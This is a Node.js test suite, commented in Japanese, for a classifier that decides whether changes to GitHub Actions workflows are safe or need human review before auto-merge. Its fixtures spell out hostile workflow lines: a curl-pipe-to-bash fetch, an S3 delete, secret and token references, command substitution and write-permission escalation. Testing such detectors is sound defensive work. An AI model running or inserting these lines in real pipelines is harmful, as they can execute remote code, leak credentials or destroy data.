"use strict";

// dev-standards#2279: workflowの変更が「安全な型だけ」かの判定（報告だけの段階）のテスト。
// 許可する型を1つずつ、必ず止める型を1つずつ、固定する。実際のPR（#2218〜#2220）の差分も固定する。

const test = require("node:test");
const assert = require("node:assert/strict");
const { classifyWorkflowFile, classifyWorkflowChanges } = require("./workflowChangePolicy");
const { evaluateAutoMergePolicy } = require("./autoMergePolicy");

const WF = ".github/workflows/lint.yml";
const body = (removed, added) => [...removed.map((line) => `-${line}`), ...added.map((line) => `+${line}`)];
const diff = (removed, added, filename = WF, extra = {}) => ({
  filename,
  status: "modified",
  patch: ["@@ -1,3 +1,3 @@", " head", ...body(removed, added), " tail"].join("\n"),
  ...extra,
});
const PIN = "      uses: bamiyanapp/dev-standards/.github/workflows/reusable-ci.yml@";
const mermaid = (paths) => `      mermaid_doc_paths: "${paths}"`;

const SAFE = [
  ["コメントの書き換え", ["  # 旧"], ["  # 新"], "コメント"],
  ["コメントの追加", [], ["  # 理由: 検査を足した"], "コメント"],
  ["空行の追加", [], [""], "コメント"],
  ["ステップ名の書き換え", ["      - name: テストする"], ["      - name: 単体テストを実行する"], "名前"],
  ["ログ文言の書き換え", ['          echo "開始します"'], ['          echo "テストを開始します"'], "ログ文言"],
  ["ログ文言の追加", [], ["          echo '完了しました'"], "ログ文言"],
  ["dev-standards の版の数字", [`${PIN}v2.1.0`], [`${PIN}v2.1.1`], "版の数字"],
  ["self_ref の版", ['      self_ref: "v2.1.0"'], ['      self_ref: "v2.1.1"'], "版の数字"],
  ["図の対象の文書の追加", [mermaid("docs/a.md")], [mermaid("docs/a.md\\ndocs/b.md")], "図の対象の文書"],
];

for (const [label, removed, added, kind] of SAFE) {
  test(`安全な型: ${label}`, () => {
    const result = classifyWorkflowFile(diff(removed, added));
    assert.equal(result.safe, true, JSON.stringify(result));
    assert.deepEqual(result.kinds, [kind]);
  });
}

const UNSAFE = [
  ["権限の拡大（read→write）", ["  actions: read"], ["  actions: write"], /書き込み権限/],
  ["contents: write", ["  contents: read"], ["  contents: write"], /書き込み権限/],
  ["permissions の追加", [], ["permissions:"], /権限/],
  ["id-token の追加", [], ["  id-token: write"], /権限/],
  ["secrets の参照", [], ["          token: ${{ secrets.TOKEN }}"], /秘密情報/],
  ["GITHUB_TOKEN の参照", [], ["        GH: $GITHUB_TOKEN"], /秘密情報/],
  ["名前に式を入れる", ["      - name: a"], ["      - name: ${{ secrets.X }}"], /秘密情報/],
  ["トリガー（pull_request_target）の追加", [], ["  pull_request_target:"], /トリガー/],
  ["トリガー（on:）の書き換え", ["on:"], ["on: push"], /トリガー/],
  ["外部 action の追加", [], ["      - uses: actions/checkout@v7"], /uses/],
  ["版を @main にする", [`${PIN}v2.1.0`], [`${PIN}main`], /uses/],
  ["版を SHA にする", [`${PIN}v2.1.0`], [`${PIN}0123456789abcdef0123456789abcdef01234567`], /uses/],
  ["メジャー更新", [`${PIN}v2.1.0`], [`${PIN}v3.0.0`], /uses/],
  ["ダウングレード", [`${PIN}v2.1.1`], [`${PIN}v2.1.0`], /uses/],
  ["v2.1.1-evil", [`${PIN}v2.1.0`], [`${PIN}v2.1.1-evil`], /uses/],
  ["curl | bash", [], ["        run: curl -s https://example.com/x.sh | bash"], /取得・実行/],
  ["bash -c", [], ["        run: bash -c 'x'"], /取得・実行/],
  ["git push", [], ["        run: git push origin HEAD"], /書き込み・公開/],
  ["aws の削除", [], ["        run: aws s3 rm s3://x"], /書き込み・公開/],
  ["式の直接の埋め込み", [], ['          echo "${{ github.event.issue.title }}"'], /式/],
  ["runs-on の変更", ["  runs-on: ubuntu-latest"], ["  runs-on: self-hosted"], /実行環境/],
  ["environment の追加", [], ["    environment: production"], /実行環境/],
  ["continue-on-error の追加", [], ["    continue-on-error: true"], /検査の強さ/],
  ["if の書き換え", ["    if: github.ref == 'x'"], ["    if: false"], /検査の強さ/],
  ["needs の削除", ["    needs: lint"], [], /検査の強さ/],
  ["失敗を握りつぶす", ["        run: npm test"], ["        run: npm test || true"], /握りつぶ/],
  ["検査の削除", ["        run: npm test"], [], /分類できない/],
  ["run の書き換え", ["        run: npm test"], ["        run: npm run test:ci"], /分類できない/],
  ["ログ文言に変数を入れる", ['          echo "a"'], ['          echo "$HOME"'], /分類できない/],
  ["ログ文言にコマンド置換を入れる", ['          echo "a"'], ['          echo "$(id)"'], /分類できない/],
  ["コメントを、コードにする", ["  # a"], ["  a: 1"], /分類できない/],
  ["行数の合わない書き換え", ["  x: 1", "  y: 2"], ["  x: 3"], /行数/],
  ["図の対象に、上の階層を入れる", [mermaid("docs/a.md")], [mermaid("docs/../x.md")], /分類できない/],
  ["図の対象に、md 以外を入れる", [mermaid("docs/a.md")], [mermaid("docs/a.md\\nscripts/x.sh")], /分類できない/],
];

for (const [label, removed, added, reason] of UNSAFE) {
  test(`必ず止める型: ${label}`, () => {
    const result = classifyWorkflowFile(diff(removed, added));
    assert.equal(result.safe, false, "人の確認に回す");
    assert.match(result.reasons.join("\n"), reason);
  });
}

test("安全な型に、危険な型が1行でも混ざったら、止める", () => {
  const mixed = diff(["  # a", "  actions: read"], ["  # b", "  actions: write"]);
  mixed.patch = ["@@ -1,4 +1,4 @@", "-  # a", "+  # b", " mid", "-  actions: read", "+  actions: write", " tail"].join("\n");
  assert.equal(classifyWorkflowFile(mixed).safe, false);
});

test("1回の更新で、版の数字が2つにわかれたら、止める", () => {
  const patch = ["@@ -1,5 +1,5 @@", ` a`, `-${PIN}v2.1.0`, `+${PIN}v2.1.1`, " mid", `-${PIN}v2.1.0`, `+${PIN}v2.1.2`, " tail"].join("\n");
  const result = classifyWorkflowFile({ filename: WF, status: "modified", patch });
  assert.match(result.reasons.join("\n"), /1つにそろっていません/);
});

const DENIED = ["claude", "claude-pickup", "claude-repick", "reusable-claude-pickup", "reusable-claude-pr-watch", "cd", "reusable-cd", "release", "release-please", "merge-on-approval", "reusable-ci"];

for (const name of DENIED) {
  test(`対象外のworkflow（コメントだけの変更でも止める）: ${name}.yml`, () => {
    const result = classifyWorkflowFile(diff(["# a"], ["# b"], `.github/workflows/${name}.yml`));
    assert.equal(result.safe, false);
    assert.match(result.reasons[0], /対象外/);
  });
}

test("検査だけのworkflowは、対象外にしない（ci.yml・reusable-codeql.yml・lint.yml）", () => {
  for (const name of ["ci", "reusable-codeql", "lint"]) {
    assert.equal(classifyWorkflowFile(diff(["# a"], ["# b"], `.github/workflows/${name}.yml`)).safe, true, name);
  }
});

test("新規・削除・移動・差分なし・読めない差分・workflow以外は、止める", () => {
  const ok = diff(["# a"], ["# b"]);
  assert.equal(classifyWorkflowFile({ ...ok, status: "added" }).safe, false);
  assert.equal(classifyWorkflowFile({ ...ok, status: "removed" }).safe, false);
  assert.equal(classifyWorkflowFile({ ...ok, previous_filename: ".github/workflows/old.yml" }).safe, false);
  assert.equal(classifyWorkflowFile({ ...ok, patch: undefined }).safe, false);
  assert.equal(classifyWorkflowFile({ ...ok, patch: `${ok.patch}\n\\ No newline at end of file` }).safe, false);
  assert.equal(classifyWorkflowFile({ ...ok, filename: ".github/actions/x/action.yml" }).safe, false);
  assert.equal(classifyWorkflowFile({ ...ok, filename: "docs/a.md" }).safe, false);
});

test("classifyWorkflowChanges: workflowのファイルだけを分類する", () => {
  const reports = classifyWorkflowChanges([diff(["# a"], ["# b"]), { filename: "docs/a.md", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" }]);
  assert.deepEqual(reports.map((report) => report.filename), [WF]);
});

// ---- 実際のPRの差分（#2218〜#2220） ----
const REAL_2218_PR_WATCH = {
  filename: ".github/workflows/claude-pr-watch.yml",
  status: "modified",
  patch: ["@@ -12,7 +12,7 @@ permissions:", "   contents: write", "   pull-requests: write", "   issues: write", "-  actions: read", "+  actions: write", "   checks: read", "   id-token: write", " "].join("\n"),
};
const REAL_2219_CODEQL = {
  filename: ".github/workflows/reusable-codeql.yml",
  status: "modified",
  patch: ["@@ -1,6 +1,6 @@", " name: Reusable CodeQL", " ", "-# CodeQLは他のCIジョブ（reusable-ci.ymlのfrontend-test/backend-test等）とは独立した", "+# CodeQLは他のCIジョブ（reusable-ci.ymlのpackage-test等）とは独立した", " # ワークフローとして提供する。理由:"].join("\n"),
};
const OLD_PATHS = "docs/ci-cd/cicd-security/cicd-pipeline-specification/README.md\\ndocs/infra-auth/lambda-api-firebase-auth-pattern/README.md\\n.claude/skills/git-workflow/SKILL.md\\ndocs/ai-ops/auto-pickup/claude-auto-pickup-architecture.md";
const REAL_2220_CI = diff([mermaid(OLD_PATHS)], [mermaid(`${OLD_PATHS}\\ndocs/ai-ops/automerge/auto-merge-decision/README.md`)], ".github/workflows/ci.yml");

test("実例 #2218: 権限を write に広げる差分は、止まる（対象外のファイルでもあり、権限の拡大でもある）", () => {
  assert.match(classifyWorkflowFile(REAL_2218_PR_WATCH).reasons[0], /対象外/);
  const asLint = classifyWorkflowFile({ ...REAL_2218_PR_WATCH, filename: WF });
  assert.equal(asLint.safe, false);
  assert.match(asLint.reasons.join("\n"), /書き込み権限/);
});

test("実例 #2219: reusable-ci.yml は対象外で止まるが、reusable-codeql.yml のコメントだけの変更は、通る", () => {
  assert.equal(classifyWorkflowFile(diff(["# a"], ["# b"], ".github/workflows/reusable-ci.yml")).safe, false);
  const result = classifyWorkflowFile(REAL_2219_CODEQL);
  assert.equal(result.safe, true);
  assert.deepEqual(result.kinds, ["コメント"]);
});

test("実例 #2220: ci.yml の mermaid_doc_paths へ、文書を足すだけの変更は、通る", () => {
  const result = classifyWorkflowFile(REAL_2220_CI);
  assert.equal(result.safe, true, JSON.stringify(result));
  assert.deepEqual(result.kinds, ["図の対象の文書"]);
});

// ---- 報告だけの段階: 判定は変えず、理由の文に書き添える ----
const evaluate = (diffs, over = {}) =>
  evaluateAutoMergePolicy({ author: "claude[bot]", files: diffs.map((file) => file.filename), allowedAuthors: "claude[bot]", diffs, ...over });

test("報告だけ: 安全な型だけでも、いまは、人の確認を残す。理由の文に、報告を書き添える", () => {
  const result = evaluate([REAL_2219_CODEQL]);
  assert.equal(result.manualReview, true, "判定は、変えない");
  assert.match(result.reasons[0], /reusable-codeql\.yml`（報告のみ: 安全な型だけ（コメント）。有効化したあとは/);
});

test("報告だけ: 危険な型を含むときは、理由を書き添える", () => {
  const result = evaluate([REAL_2218_PR_WATCH]);
  assert.equal(result.manualReview, true);
  assert.match(result.reasons[0], /claude-pr-watch\.yml`（報告のみ: 人の確認が要る型を含む。対象外のworkflowです/);
});

test("報告だけ: 差分が無いとき・workflow以外には、書き添えない（判定は、これまでどおり）", () => {
  assert.equal(evaluate([], { files: [".github/workflows/lint.yml"] }).reasons[0], "CI/CDを変更しています: `.github/workflows/lint.yml`");
  const infra = evaluate([], { files: ["infra/hosting.yml"] });
  assert.equal(infra.reasons[0], "インフラ/IAMを変更しています: `infra/hosting.yml`");
});
